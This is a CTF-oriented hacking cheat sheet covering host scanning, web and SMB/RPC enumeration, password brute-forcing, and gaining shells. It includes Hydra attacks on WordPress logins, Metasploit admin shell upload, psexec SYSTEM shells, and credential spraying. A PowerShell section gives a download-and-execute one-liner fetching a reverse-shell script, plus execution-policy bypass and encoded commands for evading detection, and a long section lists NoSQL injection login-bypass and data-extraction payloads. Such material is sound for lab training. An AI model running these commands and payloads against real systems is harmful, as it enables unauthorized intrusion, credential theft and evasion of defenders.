# System Hacking

Host discovery, service enumeration, and gaining a foothold — Nmap, SMB, RPC, WordPress, NoSQL injection and more.

## Nmap Scanning

To discover hosts, services, and vulnerabilities efficiently in CTF environments, Nmap is a critical tool. Below are curated commands and strategies:

---

### 🔍 Discover Live Hosts in a Subnet:

```bash
nmap -sn 10.10.0.0/24
```

Use this to quickly find which machines are up.

### 🔧 Service and Version Detection:

```bash
nmap -sV <HOST_IP>
```

Identify open ports and the version of services running.

### 🚨 Vulnerability Scanning:

```bash
nmap --script vuln <HOST_IP>
```

Uses default vulnerability detection scripts against known services.

### 🔍 Aggressive Full Port + OS Detection + Script Scanning:

```bash
nmap -sS -T4 -A -p- <HOST_IP>
```

Scans all 65535 TCP ports with OS, version detection, script scanning and traceroute.

### 🔐 SSL/TLS Enumeration:

```bash
nmap --script ssl-enum-ciphers -p 443 <HOST_IP>
```

Displays supported SSL/TLS ciphers for HTTPS services.

---

## 🎯 Pro Tips for CTFs:

- **Scan Specific Ports Quickly:**

```bash
nmap -sS -p 21,22,80,443 <HOST_IP>
```

Focus on commonly used service ports.

- **Use Top Ports Only (Fast Scan):**

```bash
nmap --top-ports 100 -T4 <HOST_IP>
```

Scans the 100 most common ports.

- **UDP Scanning:**

```bash
nmap -sU -T4 -F <HOST_IP>
```

Useful for services like DNS (53), SNMP (161).

- **Brute Force Login Scripts (use responsibly):**

```bash
nmap --script ftp-brute -p 21 <HOST_IP>
```

Try brute force login on exposed FTP.

- **Find HTTP Hidden Paths or Directories:**

```bash
nmap --script http-enum -p 80 <HOST_IP>
```

List web directories.

- **Detect SMB Shares:**

```bash
nmap --script smb-enum-shares -p 445 <HOST_IP>
```

Helpful for lateral movement or sensitive info.

- **Aggressive Script Scan for All Services:**

```bash
nmap -sC -sV <HOST_IP>
```

Runs a set of default scripts for information gathering.

- **Scan Output to File (For Notes):**

```bash
nmap -sV -oN scan.txt <HOST_IP>
```

Useful for documentation or later review.

---

Leverage Nmap's script database (`ls /usr/share/nmap/scripts/`) to explore more targeted scripts based on your CTF scenario.

Stay stealthy when required, and always adapt your scanning strategy to the time constraints and rules of the challenge.

## Netdiscover Scanning

To passively discover machines on the network, use **Netdiscover**. It listens for ARP requests to identify live hosts without sending packets, making it ideal for stealth reconnaissance in CTFs or red team exercises.

```bash
netdiscover -i <INTERFACE>
```

If unsure of your interface, identify it using:

```bash
ip a
# or
ifconfig
```

**Sample Output:**

```
Currently scanning: 192.168.17.0/16   |   Screen View: Unique Hosts
3 Captured ARP Req/Rep packets, from 8 hosts.   Total size: 480
_____________________________________________________________________________
 IP              At MAC Address       Count     Len  MAC Vendor / Hostname      
-----------------------------------------------------------------------------
192.168.1.1      11:22:33:44:55:66         1      60  NETGEAR                                                       
192.168.1.2      21:22:33:44:55:66         1      60  Apple, Inc.                                                   
192.168.1.8      41:22:33:44:55:66         1      60  Intel Corporate 
```

---

## 🎯 Pro Tips for CTFs Using Netdiscover:

- **Use with `-r` flag to scan specific subnet range:**

```bash
netdiscover -r 10.10.0.0/24
```

Faster than default mode for known ranges (e.g., in HackTheBox or TryHackMe labs).

- **Combine with Wireshark or tcpdump:**
Use `netdiscover` to find active hosts and then monitor them with packet sniffers.

- **Scan for MAC vendor anomalies:**
Identify devices with spoofed MACs (e.g., "Private" or "Unknown") which might be attacker-controlled.

- **Run in background during a CTF session:**
Keep `netdiscover` running in a separate terminal to monitor new devices that join the network.

- **Use in stealth mode:**
Unlike Nmap, this does not actively probe. Good for avoiding detection in blue team CTF scenarios.

---

**Important:** Netdiscover works only on local networks. It cannot discover hosts outside of your subnet.

For maximum effectiveness, always complement passive scanning with active tools (like Nmap) once initial targets are discovered.

---

## Nikto Scanning

To scan for web vulnerabilities using **Nikto**, a powerful web server scanner that tests for thousands of known issues.

```bash
nikto -h <HOST_IP>
```

This tool is effective for identifying outdated software, insecure configurations, and common CVEs.

---

## 🎯 Pro Tips for CTFs Using Nikto:

- **Scan HTTPS hosts with SSL support:**

```bash
nikto -h https://<HOST_IP>
```

Detects SSL-specific vulnerabilities.

- **Save output to a file for review or reporting:**

```bash
nikto -h <HOST_IP> -output nikto_scan.txt
```

Useful for documentation or post-exploitation analysis.

- **Scan specific ports (e.g., 8080, 8443):**

```bash
nikto -h <HOST_IP> -p 8080
```

Often CTFs run web servers on non-standard ports.

- **Use with web proxies (e.g., Burp Suite):**

```bash
nikto -h <HOST_IP> -useproxy http://127.0.0.1:8080
```

Intercept and analyze requests manually.

- **Combine with other tools:**
Use Nikto findings to feed into further attacks with tools like `gobuster`, `wpscan`, or custom scripts.

---

**Note:** Nikto is noisy and easily detectable. Avoid using in stealth/red team scenarios unless allowed.

## Web Server Enumeration

When ports **80 (HTTP)** or **443 (HTTPS)** are open, it likely indicates a web service. This presents an opportunity to enumerate for flags, directories, and version-specific vulnerabilities.

---

## 🔍 Basic Web Checks

- **Check for hidden paths (robots.txt):**

```bash
curl http://<HOST_IP>/robots.txt
```

Common in CTFs for holding easter eggs or clues.

- **Identify the Web Server and Version:**

```bash
curl -I <HOST_IP>
```

**Sample Output:**

```
HTTP/1.1 200 OK
Date: Mon, 11 May 2020 05:18:21
Server: gws
Last-Modified: Mon, 11 May 2020 05:18:21
Content-Length: 4171
Content-Type: text/html
Connection: Closed
```

Look at the `Server:` header to find out if it’s Apache, Nginx, or a specific vendor.

---

## 🛡️ If Port 80 is Closed But Expected to Be Open

This may indicate:

- Presence of **Intrusion Detection System (IDS)**
- **Port knocking** mechanism in place

### Workarounds:

- **Rescan with a delay:**

```bash
sleep 10 && nmap -p 80 <HOST_IP>
```

Sometimes port availability changes after time or after other ports are probed.

- **Use TCP connect scan to bypass SYN scan restrictions:**

```bash
nmap -p 80 -sT <HOST_IP>
```

Example output:

```
PORT     STATE  SERVICE
80/tcp   closed http
```

SYN scans (`-sS`) may be blocked or filtered by the firewall, while `-sT` (full TCP handshake) can bypass it in some setups.

---

## 🎯 Pro Tips for CTFs:

- **Use tools like `whatweb` or `wappalyzer`** to detect CMS or frameworks.

```bash
whatweb <HOST_IP>
```

- **Combine with `gobuster` or `dirsearch`** for brute-forcing directories:

```bash
gobuster dir -u http://<HOST_IP> -w /usr/share/wordlists/dirb/common.txt
```

- **Always check for default creds if CMS is identified** (e.g., `admin:admin`, `guest:guest`).

- **Use Burp Suite or ZAP for deeper inspection** when a login portal or forms are found.

- **Try alternative ports like 8080, 8000, or 8443** if no web app is found on 80/443.

---

Web services often hold CTF flags in directories, source code comments, or misconfigurations. Always inspect thoroughly!

---

## 📂 Directory Bursting

To enumerate hidden directories and files on a web server, directory brute-forcing is essential in CTFs.

### Using `wfuzz`:

```bash
wfuzz -u http://<HOST_IP>/FUZZ/ -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt
```

### Using `gobuster` (faster alternative):

```bash
gobuster dir -u http://<HOST_IP>/ -w /usr/share/wordlists/dirb/common.txt -t 50
```

### Using `dirsearch` (Python-based tool):

```bash
python3 dirsearch.py -u http://<HOST_IP>/ -e php,html,txt -x 403,404
```

---

## 🎯 Pro Tips for CTFs:

- **Try multiple extensions**: CTF flags are often hidden as `.php`, `.txt`, `.bak`, etc.

```bash
-gobuster -x php,txt,bak
```

- **Use recursive mode** in tools like `dirsearch` to go deep into discovered folders.

- **Filter out 403/404 responses** to reduce noise and focus on valid paths.

- **Look for backup files or config leaks** like `.git/`, `config.php`, `.env`.

- **Scan for hidden parameters** using `wfuzz`:

```bash
wfuzz -c -z file,/usr/share/wordlists/dirb/common.txt --hc 404 http://<HOST_IP>/index.php?FUZZ=test
```

- **Check robots.txt and sitemap.xml** for hints to hidden pages.

---

## 🧠 Generating Wordlist from the Website

Use `cewl` to crawl a target website and generate a custom wordlist based on its content—useful for password attacks, username discovery, or directory bruteforcing.

### Basic Usage:

```bash
cewl -w wordlist.txt -d 10 -m 1 http://<SERVER_IP>/
```

### Word Count:

```bash
wc wordlist.txt
# 354  354 2459 wordlist.txt
```

---

## 🎯 Pro Tips for CTFs:

- **Increase depth (`-d`)** to extract words from deeper pages (e.g., `/about`, `/team`, `/login`).
- **Use `-e`** to include email addresses in output:

```bash
cewl -e -w emails.txt http://<HOST_IP>/
```

- **Use in combo with Hydra or Burp** for login brute-force attacks.
- **Run with a custom user-agent (`-a`)** to bypass basic WAFs:

```bash
cewl -a "Mozilla/5.0" -w wordlist.txt http://<HOST_IP>/
```

- **Use `--with-numbers`** if the site includes numbers in words (e.g., `admin123`).

---

## 📁 SMB is Open

When ports **139/445** are open, the target may be running **SMB (Server Message Block)**—commonly misconfigured in CTFs, making it a goldmine for enumeration and exploitation.

---

### 🔍 Anonymous Share Enumeration

```bash
smbclient -L \\\\<HOST_IP>
```

Lists available shares. If successful without credentials, the server allows anonymous login.

---

### 📂 Mounting SMB Share (Anonymous or Authenticated)

```bash
mkdir /mnt/smb
mount -t cifs //<HOST_IP>/<SHARE> /mnt/smb/ -o guest
```

Or use credentials:

```bash
mount -t cifs //<HOST_IP>/<SHARE> /mnt/smb/ -o username=<user>,password=<pass>
```

---

### 🔐 With Credentials – Using `smbmap`

```bash
smbmap -H <HOST_IP> -u administrator -p password
```

Enumerates shares, permissions, and access level.

---

### 🚀 Gaining Shell – Using `psexec.py`

```bash
python3 /opt/impacket/examples/psexec.py administrator@<HOST_IP>
```

If credentials are valid and ADMIN$ is accessible, this will drop you into a SYSTEM shell.

---

## 🎯 Pro Tips for CTFs:

- **Use `enum4linux`** for a quick, detailed SMB sweep:

```bash
enum4linux -a <HOST_IP>
```

- **Look for backup files or password.txt in shares** like `Backups`, `Users`, or `C$`.

- **Use `smbclient` interactively** to explore shares:

```bash
smbclient \\\\<HOST_IP>\\Backups
smb: \> ls
```

- **Try null sessions (`-N`)**:

```bash
smbclient -L //<HOST_IP> -N
```

- **If `psexec.py` fails**, try `wmiexec.py`, `smbexec.py`, or `atexec.py` (from Impacket).

- **Automate with tools like `crackmapexec`** for wide-scale credential spraying:

```bash
crackmapexec smb <HOST_IP> -u users.txt -p passwords.txt
```

---

## 💾 To Extract and Mount VHD Drive Files

Virtual Hard Disk (VHD) files are often found in forensic or Windows-based CTF challenges. These can contain hidden flags, user profiles, or sensitive files.

---

### 📦 List Contents of the VHD

```bash
7z l <FILENAME>.vhd
```

Quickly inspects the archive to confirm structure before mounting.

---

### 🔗 Mount VHD with Guestmount

```bash
guestmount --add <FILENAME>.vhd --inspector -ro -v /mnt/vhd
```

- `--inspector`: Auto-detects and mounts the correct partition.
- `-ro`: Mounts as **read-only** (safe for analysis).
- `-v`: Enables verbose output.

Make sure `libguestfs-tools` is installed.

---

## 🎯 Pro Tips for CTFs:

- **Always check for `.flag`, `.txt`, or `.zip` inside `Desktop`, `Downloads`, `Documents`.**
- **Search for browser histories or credentials** in:
  - `AppData/Roaming`
  - `Users/<name>/Recent`
- **If guestmount fails**, try manual partition detection:

```bash
fdisk -l <FILENAME>.vhd
```

Then mount using loop device:

```bash
mount -o ro,loop,offset=<OFFSET> <FILENAME>.vhd /mnt/vhd
```

- **Use `strings` or `binwalk`** to extract clues from within the VHD file:

```bash
strings <FILENAME>.vhd | grep flag
```

---

## 🔍 To Search for Exploits on Metasploit by Name

Use `searchsploit` to quickly find known exploits or vulnerabilities from the Exploit-DB repository.

### Basic Usage:

```bash
searchsploit apache 1.2.4
```

Searches for Apache version-specific exploits in the local database.

---

## 🎯 Pro Tips for CTFs:

- **Use `-x` to open the exploit directly:**

```bash
searchsploit -x exploits/unix/remote/12345.txt
```

- **Mirror the database to ensure it’s up to date:**

```bash
searchsploit -u
```

- **Use quotes for precise matching:**

```bash
searchsploit "Apache 2.4.49"
```

- **Search inside PoCs for keywords (e.g., RCE, LFI):**

```bash
searchsploit --www | grep RCE
```

- **Search using CVE-ID if known:**

```bash
searchsploit CVE-2021-41773
```

- **For Metasploit directly:**

```bash
msfconsole
> search type:exploit name:apache
```

---

## 📰 WordPress Open

If `/wp-login.php` is discovered during web enumeration, the target is likely running WordPress—a common and often vulnerable CMS in CTFs.

---

### 🔑 Brute Force Login with Hydra

```bash
hydra -V -l admin -P wordlist.dic <HOST_IP> http-post-form '/wp-login.php:log=^USER^&pwd=^PASS^&wp-submit=Log+In:F=Invalid username'
```

- Adjust `F=` string based on response for failed login.
- Capture login POST parameters using **Burp Suite**.

---

### 🔎 Scan for Plugins, Themes, and Vulnerabilities with WPScan

```bash
gem install wpscan
wpscan --url http://<HOST_IP> --enumerate u,vt,tt,cb,dbe --plugins-detection aggressive
```

- Use with credentials:

```bash
wpscan --url http://<HOST_IP> --usernames admin --passwords wordlist.dic
```

---

### 🐚 Reverse Shell via Admin Upload (Metasploit)

```bash
msfconsole
use exploit/unix/webapp/wp_admin_shell_upload
set RHOST <HOST_IP>
set USERNAME admin
set PASSWORD <password>
run
```

---

## 🎯 Pro Tips for CTFs:

- **Check `/readme.html` or `wp-includes/version.php`** for WordPress version leakage.
- **Always enumerate users first** to reduce brute force attempts:

```bash
wpscan --url http://<HOST_IP> --enumerate u
```

- **Scan for outdated plugins/themes**—they’re frequent attack vectors.
- **Look for writable upload directories or `eval()` usage** in plugin files.
- **Try LFI/SQLi on lesser-known plugins** if source code or version is known.

---

## 🛰️ RPC Open

If port **135** (or **445** with RPC over SMB) is open, it indicates a Windows host with Remote Procedure Call (RPC) capabilities. Misconfigured RPC access can expose usernames, shares, and domain info.

---

### 🔐 Anonymous RPC Login

```bash
rpcclient -U "" <HOST_IP>
```

Press **Enter** when prompted for a password to attempt a null session.

---

## 🎯 Pro Tips for CTFs:

- **Enumerate users:**

```bash
rpcclient <HOST_IP> -U "" -c "enumdomusers"
```

- **Get detailed user info:**

```bash
rpcclient <HOST_IP> -U "" -c "queryuser RID"
```

- **Enumerate groups:**

```bash
rpcclient <HOST_IP> -U "" -c "enumdomgroups"
```

- **Find policies or domain info:**

```bash
rpcclient <HOST_IP> -U "" -c "getdompwinfo"
```

- **Chain with `smbclient`** to access user directories based on enum results.

- **Use RID cycling to brute-force usernames:**

```bash
rpcclient <HOST_IP> -U "" -c "lookupsids S-1-5-21-XXXX-XXXX-XXXX-500"
```

- **If credentials are found**, use them with `rpcclient -U user%pass <HOST>` for full access.

---

## 💻 PowerShell

PowerShell is a powerful post-exploitation and enumeration tool on Windows machines.

---

### 🚫 Bypass Execution Policy

```bash
powershell.exe -exec bypass
```

Allows execution of unsigned scripts without modifying system-wide policy.

---

## 🎯 Pro Tips for CTFs:

- **Download and execute payloads:**

```powershell
powershell -c "IEX (New-Object Net.WebClient).DownloadString('http://<IP>/rev.ps1')"
```

- **Run encoded commands to evade detection:**

```bash
powershell -EncodedCommand <Base64Payload>
```

- **Use PowerView or Nishang** for enumeration, privilege escalation, and persistence.

- **Use `-w hidden` to suppress PowerShell window (post-exploit):**

```bash
powershell -w hidden -exec bypass -File script.ps1
```

- **Enumerate system info, users, and network:**

```powershell
Get-LocalUser
Get-LocalGroupMember administrators
Get-NetIPAddress
```

---

## 🧬 NoSQL Injection – Full CTF Exploitation Guide

---

### 🔓 Login Bypass Payloads

These exploit MongoDB’s flexible querying:

```bash
username[$ne]=null&password[$ne]=null
username[$gt]=admin&password[$gt]=admin
username[$regex]=.*&password[$regex]=.*
username[$in][]=admin&password[$in][]=admin
```

These payloads allow login by returning `true` on any non-null or regex match.

---

## 🛠️ Common Injection Entry Points

| Injection Vector | Description |
| --- | --- |
| URL parameters | `?username[$ne]=1&password[$ne]=1` |
| Form fields (POST) | login inputs |
| JSON body (APIs) | `{"username": {"$ne": null}}` |
| HTTP headers | `X-User: {"$gt": ""}` |

---

## 🧪 Blind NoSQL Injection (User Enumeration)

Try brute-forcing usernames one letter at a time:

```bash
username[$regex]=^a&password[$ne]=x
username[$regex]=^adm&password[$ne]=x
```

Check for response differences to confirm partial matches.

---

### 🔍 Extract Usernames via Regex

This helps discover valid users:

```bash
username[$regex]=^admin&password[$ne]=anything
```

---

## 🧠 Extract Password Length (with `$where`)

If `$where` is supported (JS injection):

```bash
username=admin&password[$where]=this.password.length==6
```

Enumerate the length first, then extract char-by-char.

---

## 🔁 Time-Based Injection (Timing Attacks)

If errors don’t help, exploit time:

```bash
username=admin&password[$where]=sleep(5000)
```

Or for some frameworks:

```bash
username=admin&password[$where]=function() { sleep(5000); return true; }
```

If delay occurs, injection is successful.

---

## 🧰 Automated Tools

### 🛠️ NoSQLMap

```bash
git clone https://github.com/codingo/NoSQLMap
cd NoSQLMap
python3 nosqlmap.py
```

Use for:

- Dumping DBs
- Enumerating users
- Authentication bypass
- JS injection exploitation

### 🐍 Burp Suite + Intruder

1. Intercept login POST request.
2. Send to Intruder.
3. Fuzz with:
   - `[$ne]=1`
   - `[$regex]=^a`
   - `[$where]=...`

Monitor responses for variations.

---

## 🔐 Privilege Escalation / Admin Hijack

If user exists:

```bash
username=admin&password[$ne]=invalid
```

If login succeeds, you’ve confirmed user `admin` exists.

To bypass:

```bash
username=admin&password[$gt]=
```

If admin panel access is via role:

```bash
role[$eq]=admin
```

---

## 🧨 Escaping Filters

Bypass weak sanitization:

- Use array parameters: `username[$in][]`
- Encode special characters: `%24ne`, `%24regex`
- JSON nested injection:

```json
{"user":{"$gt":""}}
```

---

## 🎯 Final CTF Tips:

- **Check login, search, filter, and API endpoints**—anywhere user input reaches MongoDB.
- **Explore headers (`X-User`, `X-Auth`)** for NoSQL injection in hidden APIs.
- **Always enumerate usernames before attempting bruteforce**.
- **Look for JavaScript-enabled backends to exploit `$where`**.
- **Chain NoSQLi with LFI, RCE, or misconfigured MongoDB access**.
